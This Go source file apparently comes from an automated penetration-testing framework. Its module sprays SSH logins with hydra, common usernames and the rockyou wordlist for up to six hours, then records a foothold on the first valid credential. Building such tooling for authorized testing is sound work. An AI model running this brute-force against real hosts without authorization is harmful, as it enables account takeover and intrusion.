package server

import (
	"context"
	"encoding/json"
	"fmt"
	"log"
	"os"
	"path/filepath"
	"strings"
	"time"

	"forge/db"
)

// credentialSprayTimeout is the step timeout for the hydra rockyou spray: a long
// online spray is expected, so the ceiling is six hours.
const credentialSprayTimeout = 21600 * time.Second

// credentialFlowUsers is the built-in username list the credential spray tries.
// A config leak (task 4) prepends any username it recovers.
var credentialFlowUsers = []string{"root", "admin", "administrator", "user"}

// hasFlow reports whether a flow name is in the selected set.
func hasFlow(flows []string, name string) bool {
	for _, f := range flows {
		if f == name {
			return true
		}
	}
	return false
}

// recordFootholdFlow records one foothold_flow activity row so typedLadderComplete
// can see that a selected flow actually ran. status is executed or foothold.
func (s *Server) recordFootholdFlow(t *Task, flow, status string) {
	meta, _ := json.Marshal(map[string]any{"flow": flow, "status": status})
	s.engine.emitActivity(t, db.Activity{
		Worker: "planner", Kind: "foothold_flow",
		Summary:  fmt.Sprintf("foothold flow %s %s", flow, status),
		Metadata: meta,
	})
}

// credentialFlowSSHPort reports the SSH port (22) when enumerate recorded it on
// an asset or fact, otherwise 0.
func credentialFlowSSHPort(facts []*db.Node, assets []*db.Asset) int {
	for _, p := range footholdAssetPorts(assets) {
		if p == 22 {
			return 22
		}
	}
	for _, p := range typedReconOpenPorts(facts, assets) {
		if p.Port == 22 {
			return 22
		}
	}
	return 0
}

// writeCredentialUserList writes the built-in username list into tempDir and
// returns its path. hydra needs a file, not an inline list.
func writeCredentialUserList(tempDir string) (string, error) {
	path := filepath.Join(tempDir, "users.txt")
	body := strings.Join(credentialFlowUsers, "\n") + "\n"
	if err := os.WriteFile(path, []byte(body), 0o600); err != nil {
		return "", err
	}
	return path, nil
}

// runCredentialFlow sprays hydra with the rockyou wordlist against an SSH target
// the enumerate phase recorded, records a foothold fact on the first valid
// login, and always records a foothold_flow activity row. It makes no model
// call: a model outage cannot stop or choose this spray. A missing wordlist is
// recorded as evidence and no process is started.
func (s *Server) runCredentialFlow(ctx context.Context, t *Task, goal string, facts []*db.Node, assets []*db.Asset) ([]string, bool) {
	host := typedEnumHost(goal)
	port := credentialFlowSSHPort(facts, assets)
	if host == "" || port == 0 {
		s.recordFootholdFlow(t, flowCredential, "executed")
		return []string{"credential flow executed proto=ssh no-target"}, false
	}
	tempDir, err := os.MkdirTemp("", "forge-cred-")
	if err != nil {
		s.recordFootholdFlow(t, flowCredential, "executed")
		return []string{"credential flow temp dir error"}, false
	}
	defer os.RemoveAll(tempDir)

	pass, err := rockyouPath(tempDir)
	if err != nil {
		// Error text contains wordlist-missing; do not exec hydra.
		s.recordFootholdFlow(t, flowCredential, "executed")
		return []string{"credential flow " + err.Error()}, false
	}
	users, err := writeCredentialUserList(tempDir)
	if err != nil {
		s.recordFootholdFlow(t, flowCredential, "executed")
		return []string{"credential flow userlist error"}, false
	}
	args, err := buildHydraArgs(sshBruteSpec{Host: host, Port: port, UserList: users, PassList: pass, Threads: sshBruteMaxThreads})
	if err != nil {
		s.recordFootholdFlow(t, flowCredential, "executed")
		return []string{"credential flow " + err.Error()}, false
	}

	cctx, cancel := context.WithTimeout(ctx, credentialSprayTimeout)
	defer cancel()
	out, _ := runExternal(cctx, "hydra", args)
	if creds := parseHydraCredentials(out); len(creds) > 0 {
		if rerr := recordFootholdFact(t.Store, footholdKindCredential, "ssh", creds[0].User); rerr != nil {
			log.Printf("[foothold] record credential fact: %v", rerr)
		}
		s.recordFootholdFlow(t, flowCredential, "foothold")
		return []string{EvidenceExploitationSucceeded, "credential flow foothold proto=ssh"}, true
	}
	s.recordFootholdFlow(t, flowCredential, "executed")
	return []string{"credential flow executed proto=ssh foothold=absent"}, false
}
